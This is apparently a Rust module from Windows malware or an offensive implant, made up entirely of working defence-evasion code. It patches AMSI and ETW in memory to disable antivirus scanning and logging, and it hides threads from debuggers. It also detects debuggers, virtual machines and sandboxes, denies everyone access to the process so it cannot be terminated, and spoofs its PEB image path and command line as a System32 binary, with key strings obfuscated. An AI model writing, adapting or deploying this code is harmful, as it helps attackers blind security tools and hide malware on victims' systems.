use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_PROTECTION_FLAGS, PAGE_EXECUTE_READWRITE};
use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentThread};
use windows::Win32::System::Diagnostics::Debug::{GetThreadContext, CONTEXT};
use windows::Win32::System::SystemInformation::{GetSystemInfo, SYSTEM_INFO};
use windows::Win32::System::Registry::{RegOpenKeyExA, RegQueryValueExA, RegCloseKey, HKEY_LOCAL_MACHINE, KEY_READ};
use windows::Win32::Security::{SetSecurityInfo, SE_KERNEL_OBJECT, PROTECTED_DACL_SECURITY_INFORMATION, ACL};
use windows::Win32::Security::Authorization::{BuildExplicitAccessWithNameW, SetEntriesInAclW, EXPLICIT_ACCESS_W, DENY_ACCESS, NO_INHERITANCE};
use windows::core::{w, PCSTR};
use obfstr::obfstr;
use std::ffi::CString;

const ACCESS_DENY_MASK: u32 = 0x0001 | 0x0800 | 0x0020 | 0x0002;
const CONTEXT_DEBUG_REGS: u32 = 0x00010000 | 0x00000010;

pub unsafe fn patch_amsi_etw() {
    let ntdll_str = obfstr!("ntdll.dll");
    let etw_str = obfstr!("EtwEventWrite");
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(ntdll, PCSTR(etw_str.as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 3, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 3] = [0x33, 0xC0, 0xC3];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 3);
            let _ = VirtualProtect(addr as *const _, 3, old, &mut old);
        }
    }
    let amsi_str = obfstr!("amsi.dll");
    let scan_str = obfstr!("AmsiScanBuffer");
    if let Ok(amsi) = LoadLibraryA(PCSTR(amsi_str.as_ptr() as *const u8)) {
        if let Some(addr) = GetProcAddress(amsi, PCSTR(scan_str.as_ptr() as *const u8)) {
            let mut old = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(addr as *const _, 8, PAGE_EXECUTE_READWRITE, &mut old);
            let patch: [u8; 8] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00];
            std::ptr::copy_nonoverlapping(patch.as_ptr(), addr as *mut u8, 8);
            let _ = VirtualProtect(addr as *const _, 8, old, &mut old);
        }
    }
}

pub unsafe fn hide_threads() {
    let ntdll_str = obfstr!("ntdll.dll");
    let ntsi_str = obfstr!("NtSetInformationThread");
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(ntdll_str.as_ptr() as *const u8)) {
        if let Some(nt_set) = GetProcAddress(ntdll, PCSTR(ntsi_str.as_ptr() as *const u8)) {
            let func: unsafe extern "system" fn(windows::Win32::Foundation::HANDLE, u32, *const core::ffi::c_void, u32) -> i32 = std::mem::transmute(nt_set);
            let _ = func(GetCurrentThread(), 0x11, std::ptr::null(), 0);
        }
    }
}

pub fn safe_to_run() -> bool {
    if cfg!(target_arch = "x86_64") && peb_being_debugged() { return false; }
    if hw_breakpoints_present() { return false; }
    if vm_signature() { return false; }
    if sandbox_footprint() { return false; }
    true
}

#[cfg(target_arch = "x86_64")]
fn peb_being_debugged() -> bool {
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let being_debugged = *((peb + 0x02) as *const u8);
        let nt_global_flag = *((peb + 0xBC) as *const u32);
        being_debugged != 0 || (nt_global_flag & 0x70) != 0
    }
}

#[cfg(not(target_arch = "x86_64"))]
fn peb_being_debugged() -> bool { false }

fn hw_breakpoints_present() -> bool {
    unsafe {
        let mut ctx = CONTEXT::default();
        ctx.ContextFlags = CONTEXT_DEBUG_REGS;
        if GetThreadContext(GetCurrentThread(), &mut ctx).is_err() { return false; }
        ctx.Dr0 != 0 || ctx.Dr1 != 0 || ctx.Dr2 != 0 || ctx.Dr3 != 0
    }
}

fn vm_signature() -> bool {
    unsafe {
        let sub = CString::new("HARDWARE\\DESCRIPTION\\System\\BIOS").unwrap();
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExA(HKEY_LOCAL_MACHINE, PCSTR(sub.as_ptr() as *const u8), 0, KEY_READ, &mut hkey).is_err() {
            return false;
        }
        for val in ["SystemManufacturer", "SystemProductName", "BIOSVendor"] {
            let name = CString::new(val).unwrap();
            let mut buf = [0u8; 64];
            let mut len = buf.len() as u32;
            let _ = RegQueryValueExA(hkey, PCSTR(name.as_ptr() as *const u8), None, None, Some(buf.as_mut_ptr()), Some(&mut len));
            let s = String::from_utf8_lossy(&buf[..len as usize]).to_lowercase();
            for sig in ["vmware", "qemu", "xen", "virtualbox", "hyper-v"] {
                if s.contains(sig) {
                    let _ = RegCloseKey(hkey);
                    return true;
                }
            }
        }
        let _ = RegCloseKey(hkey);
    }
    for dll in ["sbiedll.dll", "dbghelp.dll", "api_log.dll", "vboxhook.dll"] {
        let c = CString::new(dll).unwrap();
        unsafe {
            if let Ok(h) = GetModuleHandleA(PCSTR(c.as_ptr() as *const u8)) {
                if h.0 as usize != 0 { return true; }
            }
        }
    }
    false
}

fn sandbox_footprint() -> bool {
    unsafe {
        let mut si = SYSTEM_INFO::default();
        GetSystemInfo(&mut si);
        if si.dwNumberOfProcessors < 4 { return true; }
    }
    false
}

pub fn protect_process() -> Result<(), ()> {
    unsafe {
        let mut ea: EXPLICIT_ACCESS_W = std::mem::zeroed();
        BuildExplicitAccessWithNameW(&mut ea, w!("EVERYONE"), ACCESS_DENY_MASK, DENY_ACCESS, NO_INHERITANCE);
        let mut new_dacl: *mut ACL = std::ptr::null_mut();
        if SetEntriesInAclW(&[ea], None, &mut new_dacl).is_err() { return Err(()); }
        let r = SetSecurityInfo(
            GetCurrentProcess(), SE_KERNEL_OBJECT, PROTECTED_DACL_SECURITY_INFORMATION,
            None, None, Some(new_dacl as *const ACL), None,
        );
        if r.is_err() { return Err(()); }
    }
    Ok(())
}

#[cfg(target_arch = "x86_64")]
pub fn rename_peb(basename: &str) {
    let path = format!("C:\\Windows\\System32\\{}", basename);
    let w_vec: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    let bytes_wo_null = (w_vec.len() - 1) * 2;
    unsafe {
        let peb: usize;
        core::arch::asm!("mov {p}, gs:[0x60]", p = out(reg) peb);
        let params = *((peb + 0x20) as *const usize);
        let img_max = *((params + 0x62) as *const u16) as usize;
        let img_buf = *((params + 0x68) as *const *mut u16);
        if bytes_wo_null + 2 <= img_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), img_buf, w_vec.len());
            *((params + 0x60) as *mut u16) = bytes_wo_null as u16;
        }
        let cmd_max = *((params + 0x72) as *const u16) as usize;
        let cmd_buf = *((params + 0x78) as *const *mut u16);
        if bytes_wo_null + 2 <= cmd_max {
            std::ptr::copy_nonoverlapping(w_vec.as_ptr(), cmd_buf, w_vec.len());
            *((params + 0x70) as *mut u16) = bytes_wo_null as u16;
        }
    }
}

#[cfg(not(target_arch = "x86_64"))]
pub fn rename_peb(_: &str) {}
